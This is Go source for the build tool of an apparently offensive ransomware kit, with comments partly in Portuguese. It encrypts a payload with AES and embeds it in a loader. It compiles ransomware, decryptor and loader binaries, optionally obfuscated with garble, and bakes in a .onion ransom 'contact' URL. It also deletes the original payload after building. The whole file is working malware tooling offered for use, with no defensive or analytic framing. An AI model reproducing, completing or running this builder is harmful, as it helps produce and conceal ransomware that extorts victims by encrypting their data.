package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
)

// Fingerprint SHA-256 (hex) da public_key.pem de exemplo que NUNCA deve ser usada.
// Preencha com o hash real da chave de exemplo do repositório antigo.
// Enquanto estiver vazio, a validação é desativada (com warning).
const examplePubKeyFingerprint = ""

func main() {
	var (
		payloadPath = flag.String("payload", "payload.bin", "path to compiled payload")
		outDir      = flag.String("out", "build", "output directory")
		contact     = flag.String("contact", "http://your-contact.onion/decrypt", "contact URL")
		garbleBin   = flag.String("garble", "", "garble binary (empty = go build)")
		targetOS    = flag.String("os", "", "target GOOS")
		targetArch  = flag.String("arch", "", "target GOARCH")
		embedKey    = flag.String("embed-key", "0", "1 = embed key via -X (legacy); 0 = runtime stdin only")
	)
	flag.Parse()

	if _, err := os.Stat(*payloadPath); err != nil {
		die("payload not found: %v", err)
	}
	if err := os.MkdirAll(*outDir, 0755); err != nil {
		die("mkdir: %v", err)
	}

	// 1. Valida public_key.pem (aborta se for a de exemplo)
	pubPath := filepath.Join("..", "ransomware", "public_key.pem")
	if err := validatePublicKey(pubPath); err != nil {
		die("%v", err)
	}

	// 2. Gera packerKey
	packerKey := make([]byte, 16)
	if _, err := rand.Read(packerKey); err != nil {
		die("rand: %v", err)
	}
	packerHex := hex.EncodeToString(packerKey)
	fp := sha256.Sum256(packerKey)

	if err := os.WriteFile(filepath.Join(*outDir, "packer.key"), []byte(packerHex+"\n"), 0600); err != nil {
		die("write key: %v", err)
	}
	fmt.Printf("[builder] packerKey=%s\n", packerHex)
	fmt.Printf("[builder] fingerprint=%s\n", hex.EncodeToString(fp[:8]))

	// 3. Cifra payload -> encrypted_payload.bin (AES-CBC com packerKey)
	encPath := filepath.Join(*outDir, "encrypted_payload.bin")
	if err := encryptPayloadFile(*payloadPath, encPath, packerKey); err != nil {
		die("encrypt payload: %v", err)
	}
	fmt.Printf("[builder] encrypted payload -> %s\n", encPath)

	// 4. Define ldflags
	opts := buildOptions{
		garble:     *garbleBin,
		targetOS:   *targetOS,
		targetArch: *targetArch,
	}
	doEmbed := *embedKey == "1"

	var ldRansom, ldDecrypt, ldLoader string
	if doEmbed {
		ldRansom = ldflagsFor(packerHex, *contact)
		ldDecrypt = ldflagsFor(packerHex, *contact)
		ldLoader = ldflagsFor(packerHex, "")
		fmt.Println("[builder] EMBEDDING key in binaries (legacy mode)")
	} else {
		ldRansom = ldflagsNoKey(*contact)
		ldDecrypt = ldflagsNoKey("")
		ldLoader = ldflagsNoKey("")
		fmt.Println("[builder] NOT embedding key (runtime stdin only)")
	}

	// 5. Copia encrypted_payload.bin para cmd/loader (para //go:embed)
	loaderEmbedPath := filepath.Join("..", "loader", "encrypted_payload.bin")
	if err := copyFile(encPath, loaderEmbedPath); err != nil {
		die("copy payload for embed: %v", err)
	}
	defer os.Remove(loaderEmbedPath)

	// 6. Compila os 3 binários
	if err := runBuild("./../ransomware", filepath.Join("..", *outDir, "ransomware"), ldRansom, opts); err != nil {
		die("build ransomware: %v", err)
	}
	if err := runBuild("./../decryptor", filepath.Join("..", *outDir, "decryptor"), ldDecrypt, opts); err != nil {
		die("build decryptor: %v", err)
	}
	if err := runBuild("./../loader", filepath.Join("..", *outDir, "loader"), ldLoader, opts); err != nil {
		die("build loader: %v", err)
	}

	// 7. build.info
	info := fmt.Sprintf(
		"packerKey=%s\nfingerprint=%s\ncontact=%s\ntargetOS=%s\ntargetArch=%s\nembedKey=%s\npublicKeyFingerprint=%s\n",
		packerHex,
		hex.EncodeToString(fp[:8]),
		*contact,
		orDefault(*targetOS, runtime.GOOS),
		orDefault(*targetArch, runtime.GOARCH),
		*embedKey,
		publicKeyFingerprint(pubPath),
	)
	if err := os.WriteFile(filepath.Join(*outDir, "build.info"), []byte(info), 0600); err != nil {
		die("write build.info: %v", err)
	}

	_ = os.Remove(*payloadPath)
	fmt.Println("[builder] done")
}

// ======================= helpers =======================

type buildOptions struct {
	garble     string
	targetOS   string
	targetArch string
}

func publicKeyFingerprint(pemPath string) string {
	data, err := os.ReadFile(pemPath)
	if err != nil {
		return "error:" + err.Error()
	}
	h := sha256.Sum256(data)
	return hex.EncodeToString(h[:])
}

func validatePublicKey(pemPath string) error {
	if _, err := os.Stat(pemPath); err != nil {
		return fmt.Errorf("public_key.pem not found at %s: %w", pemPath, err)
	}
	if examplePubKeyFingerprint == "" {
		fmt.Printf("[builder] WARN: examplePubKeyFingerprint not set; skipping example-key check\n")
		return nil
	}
	fp := publicKeyFingerprint(pemPath)
	if fp == examplePubKeyFingerprint {
		return fmt.Errorf(
			"public_key.pem is the repository example key. Generate your own:\n" +
				"  openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:4096 -out private_key.pem\n" +
				"  openssl rsa -in private_key.pem -pubout -out cmd/ransomware/public_key.pem",
		)
	}
	return nil
}

func ldflagsFor(keyHex, contact string) string {
	parts := []string{"-s", "-w", "-X", "main.embeddedPackerKey=" + keyHex}
	if contact != "" {
		parts = append(parts, "-X", "main.embeddedContact="+contact)
	}
	return strings.Join(parts, " ")
}

func ldflagsNoKey(contact string) string {
	parts := []string{"-s", "-w"}
	if contact != "" {
		parts = append(parts, "-X", "main.embeddedContact="+contact)
	}
	return strings.Join(parts, " ")
}

func runBuild(pkgDir, outPath, ldflags string, opts buildOptions) error {
	bin := "go"
	if opts.garble != "" {
		bin = opts.garble
	}

	var args []string
	if bin == "garble" {
		args = []string{"build", "-literals", "-tiny", "-ldflags", ldflags, "-o", outPath, pkgDir}
	} else {
		args = []string{"build", "-trimpath", "-ldflags", ldflags, "-o", outPath, pkgDir}
	}

	cmd := exec.Command(bin, args...)
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	cmd.Env = os.Environ()
	if opts.targetOS != "" {
		cmd.Env = append(cmd.Env, "GOOS="+opts.targetOS)
	}
	if opts.targetArch != "" {
		cmd.Env = append(cmd.Env, "GOARCH="+opts.targetArch)
	}
	fmt.Printf("[builder] %s %s\n", bin, strings.Join(args, " "))
	return cmd.Run()
}

func encryptPayloadFile(src, dst string, key []byte) error {
	plain, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	iv := make([]byte, aes.BlockSize)
	if _, err := rand.Read(iv); err != nil {
		return err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return err
	}
	pad := aes.BlockSize - len(plain)%aes.BlockSize
	padded := make([]byte, len(plain)+pad)
	copy(padded, plain)
	for i := len(plain); i < len(padded); i++ {
		padded[i] = byte(pad)
	}
	ct := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, padded)
	out := append(iv, ct...)
	return os.WriteFile(dst, out, 0644)
}

func copyFile(src, dst string) error {
	data, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	return os.WriteFile(dst, data, 0644)
}

func orDefault(s, def string) string {
	if s == "" {
		return def
	}
	return s
}

func die(format string, args ...any) {
	fmt.Fprintf(os.Stderr, "[builder] error: "+format+"\n", args...)
	os.Exit(1)
}
